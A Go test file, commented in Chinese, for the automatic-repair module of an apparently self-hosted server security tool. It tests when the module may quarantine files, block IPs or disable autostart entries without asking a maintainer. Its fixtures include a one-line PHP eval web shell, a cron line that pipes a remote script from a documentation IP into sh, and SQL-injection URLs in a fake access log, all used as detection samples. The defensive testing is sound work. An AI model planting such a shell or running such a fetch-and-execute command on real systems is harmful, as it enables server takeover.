package autorepair

import (
	"context"
	"errors"
	"fmt"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/SunPlough/page-of-swords/project/internal/investigate"
	"github.com/SunPlough/page-of-swords/project/internal/respond"
)

// fakeResponder 只记录处置，不修改系统。
type fakeResponder struct {
	target  respond.Action
	saved   []respond.Action
	execute error
}

func (f *fakeResponder) Prepare(_ context.Context, req respond.Request) (respond.Action, error) {
	a := f.target
	a.Kind, a.Reason = req.Kind, req.Reason
	return a, nil
}

func (f *fakeResponder) Submit(a respond.Action) (respond.Action, error) {
	a.ID, a.Status, a.CreatedAt = len(f.saved)+1, respond.StatusPending, time.Now()
	f.saved = append(f.saved, a)
	return a, nil
}

func (f *fakeResponder) Approve(_ context.Context, id int, by string) (respond.Action, error) {
	a := &f.saved[id-1]
	a.Status, a.DecidedBy = respond.StatusDone, by
	if f.execute != nil {
		a.Status, a.Result = respond.StatusFailed, f.execute.Error()
	}
	return *a, f.execute
}

func (f *fakeResponder) Actions() ([]respond.Action, error) { return f.saved, nil }

func newRepairer(f *fakeResponder) (*Repairer, *[]respond.Action) {
	var notified []respond.Action
	return &Repairer{
		Responder: f, Kinds: respond.Kinds,
		Releasing: func() (bool, error) { return false, nil },
		Notify:    func(a respond.Action) { notified = append(notified, a) },
	}, &notified
}

func propose(t *testing.T, r *Repairer, kind string) respond.Action {
	t.Helper()
	a, err := r.Propose(t.Context(), respond.Request{Kind: kind, Reason: "测试"})
	if err != nil {
		t.Fatal(err)
	}
	return a
}

func expect(t *testing.T, a respond.Action, status, why string) {
	t.Helper()
	if a.Status != status || !strings.Contains(a.Evidence, why) || a.Auto != (status != respond.StatusPending) {
		t.Errorf("状态 %s（自动 %v），原因 %q，应为 %s，包含 %q", a.Status, a.Auto, a.Evidence, status, why)
	}
}

func TestQuarantineNeedsLocalEvidence(t *testing.T) {
	site, _ := filepath.EvalSymlinks(t.TempDir())
	os.Mkdir(filepath.Join(site, "uploads"), 0o755)
	const shell, normal = `<?php @eval($_POST["x"]);`, `<?php echo "你好";`
	f := &fakeResponder{}
	r, notified := newRepairer(f)
	r.SiteDirs = []string{site}
	try := func(name, content string) respond.Action {
		t.Helper()
		path := filepath.Join(site, name)
		if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
		f.target = respond.Action{File: &respond.FileTarget{Path: path}}
		return propose(t, r, respond.QuarantineFile)
	}
	expect(t, try("uploads/a.php", shell), respond.StatusDone, "上传目录")
	expect(t, try("uploads/b.php", normal), respond.StatusPending, "没有找到")
	expect(t, try("index.php", shell), respond.StatusPending, "入口")
	expect(t, try(".htaccess", shell), respond.StatusPending, "入口")
	expect(t, try("new.php", shell), respond.StatusPending, "一起出现") // 整个网站都是刚刚创建的
	if len(*notified) != 5 {
		t.Errorf("每次处置都应通知，实际 %d 次", len(*notified))
	}

	f.execute = errors.New("没有权限")
	if a := try("uploads/d.php", shell); a.Status != respond.StatusFailed || !a.Auto {
		t.Errorf("执行失败应如实记录：%+v", a)
	}
}

func TestQuarantineOutsideSiteNeedsLauncher(t *testing.T) {
	const path = "/opt/x/a"
	program := investigate.File{Path: path, Program: true, Origin: investigate.Origin{Status: investigate.OriginNone, Detail: "没有数字签名"}}
	signed, text, shell := program, program, program
	signed.Origin.Status = investigate.OriginTrusted
	text.Program = false
	shell.Signs = []string{"执行解码后的内容"}
	launcher := investigate.Autostart{ID: "service:_x", Name: "_x", Kind: investigate.StartService, Command: `cmd /c start "" "` + path + `"`}
	for _, tc := range []struct {
		file   investigate.File
		status string // 停用自启动项的结果
		ok     bool
		why    string
	}{
		{program, respond.StatusDone, true, "可疑的自启动项 _x"},
		{program, respond.StatusUndone, false, "维护者保留了"},
		{program, respond.StatusRejected, false, "维护者保留了"},
		{signed, respond.StatusDone, false, "来源可信"},
		{text, respond.StatusDone, false, "不是可执行程序"},
		{shell, respond.StatusDone, false, "网站目录之外"},
	} {
		r, _ := newRepairer(&fakeResponder{saved: []respond.Action{{Status: tc.status, Autostart: &respond.AutostartTarget{Autostart: launcher}}}})
		if v, err := r.judgeHostFile(t.Context(), tc.file); err != nil || v.ok != tc.ok || !strings.Contains(v.why, tc.why) {
			t.Errorf("%s: %+v，%v，应包含 %q", tc.status, v, err, tc.why)
		}
	}
	r, _ := newRepairer(&fakeResponder{}) // 读取本机真实的自启动项，其中没有这个程序
	if v, err := r.judgeHostFile(t.Context(), program); err != nil || v.ok {
		t.Errorf("没有其他证据时不应自动隔离：%+v，%v", v, err)
	}
}

func TestJudgeScript(t *testing.T) {
	recent, old := time.Now().Add(-time.Hour), time.Now().Add(-30*24*time.Hour)
	signs := []string{"执行解码后的内容"}
	for name, tc := range map[string]struct {
		script    investigate.File
		releasing bool
		ok        bool
	}{
		"单独出现的新文件":  {investigate.File{Signs: signs, CreatedAt: recent, Alone: true}, false, true},
		"和其他文件一起出现": {investigate.File{Signs: signs, CreatedAt: recent}, false, false},
		"原有文件":      {investigate.File{Signs: signs, CreatedAt: old, Alone: true}, false, false},
		"不知道何时出现":   {investigate.File{Signs: signs}, false, false},
		"没有特征":      {investigate.File{CreatedAt: recent, Alone: true, InUpload: true}, false, false},
		"发布期间":      {investigate.File{Signs: signs, CreatedAt: recent, Alone: true}, true, false},
		"发布期间的上传目录": {investigate.File{Signs: signs, CreatedAt: recent, InUpload: true}, true, true},
	} {
		v, err := judgeScript(tc.script, func() (bool, error) { return tc.releasing, nil })
		if err != nil || v.ok != tc.ok {
			t.Errorf("%s: %+v，%v", name, v, err)
		}
	}
}

func TestBlockUsesAccessLog(t *testing.T) {
	const attacker, cdn = "203.0.113.9", "203.0.113.10"
	now := time.Now().Format("02/Jan/2006:15:04:05 -0700")
	var log strings.Builder
	line := func(ip, url string, n int) {
		for range n {
			fmt.Fprintf(&log, "%s - - [%s] \"GET %s HTTP/1.1\" 200 12 \"-\" \"x\"\n", ip, now, url)
		}
	}
	line(attacker, "/a?id=1%20union%20select%201,2", 6)
	line(cdn, "/a?id=1%20union%20select%201,2", 6)
	line(cdn, "/index.html", 50)
	path := filepath.Join(t.TempDir(), "access.log")
	if err := os.WriteFile(path, []byte(log.String()), 0o600); err != nil {
		t.Fatal(err)
	}
	f := &fakeResponder{}
	r, _ := newRepairer(f)
	r.AccessLogs = []string{path}
	for ip, want := range map[string][2]string{
		attacker:       {respond.StatusDone, "6 次可疑请求"},
		cdn:            {respond.StatusPending, "CDN"},
		"203.0.113.11": {respond.StatusPending, "没有找到"},
	} {
		f.target = respond.Action{Address: &respond.AddressTarget{IP: netip.MustParseAddr(ip)}}
		expect(t, propose(t, r, respond.BlockIP), want[0], want[1])
	}
}

func TestJudgeAutostartAndProcess(t *testing.T) {
	for _, tc := range []struct {
		kind, command string
		ok            bool
	}{
		{investigate.StartCron, "curl http://203.0.113.9/a.sh | sh", true},
		{investigate.StartCron, "/www/server/cron/backup.sh >> /var/log/backup.log 2>&1", false},
		{investigate.StartService, `cmd /c cd /d "C:\xlog\aB\" && start "" "C:\xlog\aB\2Wx.exe"`, true},
		{investigate.StartTask, `cmd.exe /c "C:\site\start_web.cmd"`, false}, // 计划任务这样启动很常见
		{investigate.StartService, `"C:\Program Files\ToDesk\ToDesk.exe" --runservice`, false},
	} {
		if v := judgeAutostart(investigate.Autostart{Kind: tc.kind, Command: tc.command}); v.ok != tc.ok {
			t.Errorf("%s: %+v", tc.command, v)
		}
	}
	for path, want := range map[string]bool{
		"/tmp/.x/kdevtmpfsi": true, "/memfd:a (deleted)": true, `C:\Windows\Temp\a.exe`: true,
		"/usr/bin/node": false, "/opt/app/bin (deleted)": false, `C:\Program Files\App\a.exe`: false,
	} {
		if v := judgeProcess(path); v.ok != want {
			t.Errorf("%s: %+v", path, v)
		}
	}
}

func TestJudgePort(t *testing.T) {
	if v, err := judgePort(8080); err != nil || v.ok {
		t.Error("普通端口不应自动关闭", v, err)
	}
	if v, err := judgePort(6379); err != nil || !v.ok {
		t.Error("Redis 端口应可自动关闭", v, err)
	}
}

func TestLimits(t *testing.T) {
	f := &fakeResponder{target: respond.Action{Autostart: &respond.AutostartTarget{
		Autostart: investigate.Autostart{Command: "curl http://203.0.113.9/a.sh | sh"},
	}}}
	r, _ := newRepairer(f)
	for range dailyLimit {
		expect(t, propose(t, r, respond.DisableAutostart), respond.StatusDone, "下载后直接执行")
	}
	expect(t, propose(t, r, respond.DisableAutostart), respond.StatusPending, "上限")

	r.Kinds = nil
	expect(t, propose(t, r, respond.DisableAutostart), respond.StatusPending, "需要确认")
}
